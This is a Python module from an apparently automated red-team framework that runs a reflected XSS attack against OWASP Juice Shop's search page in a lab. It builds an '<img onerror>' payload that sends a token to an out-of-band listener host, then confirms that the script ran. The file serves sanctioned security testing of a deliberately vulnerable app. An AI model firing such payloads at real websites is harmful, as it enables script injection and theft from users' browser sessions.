"""Reflected XSS against Juice Shop's own search sink (not DVWA), proven by execution.

New, standalone file (not wired into the planner, not a replacement for `xss_callback.py`,
which already proves this same technique). Written to answer a direct question: of the six
named attack types also added against DVWA this session (SQLi error/union/time-blind, XSS
reflected/stored/DOM), which are real against Juice Shop specifically, inside a tight,
timeboxed check. This is the easiest of the six: Juice Shop's own documented "XSS Tier 1"
challenge is exactly this sink -- the `q` search parameter is rendered into the page without
encoding, so a payload that both survives the server's regex filter and runs when the DOM
renders it marks the challenge solved on Juice Shop's own Score Board, not just locally.

Technique and oracle are the same as `xss_callback.py`'s body context (an `<img onerror>`
payload that beacons a unique token to the OOB listener; `OobCallbackOracle` requires an
actual listener hit, never a guess from the reflected HTML alone). Kept as its own file,
duplicating a little, specifically so this session's work stays in new files only.
"""

from urllib.parse import quote

from red.adapters.browser import BrowserTool
from red.adapters.http import HttpTool
from red.lab import JUICE_SHOP, OOB_LISTENER
from red.net.record import FlowLog
from red.scope import ScopeGuard
from red.verify.export_gate import keep
from red.verify.oracle import Candidate, VerifiedFinding
from red.verify.oracles.oob import OobCallbackOracle, new_token

SEARCH_PATH = "/#/search"
RENDER_WAIT_MS = 3000


def _candidate(url: str) -> Candidate:
    return Candidate(
        domain="web_session",
        title="Reflected XSS in Juice Shop's search (XSS Tier 1)",
        cwe_id="CWE-79",
        stride_category="Tampering",
        mitre_technique_id="T1059",
        target=url,
        severity="high",
    )


async def run(
    run_id: str, *, base_url: str = JUICE_SHOP, listener: str = OOB_LISTENER,
    guard: ScopeGuard | None = None, flows: FlowLog | None = None, token: str | None = None,
) -> VerifiedFinding | None:
    token = token or new_token()
    payload = f'<img src=x onerror="new Image().src=\'{listener.rstrip("/")}/xss/{token}\'">'
    search_url = f"{base_url.rstrip('/')}{SEARCH_PATH}?q={quote(payload)}"
    async with BrowserTool(run_id, guard=guard, flows=flows) as browser:
        await browser.visit(search_url, wait_ms=RENDER_WAIT_MS)
    with HttpTool(run_id, guard=guard, flows=flows) as http:
        verdict, proof = OobCallbackOracle(
            http, token, listener=listener,
            requests=[{"method": "GET", "path": SEARCH_PATH, "note": f"q={payload}"}],
        ).judge()
    return keep(_candidate(search_url), verdict, proof)
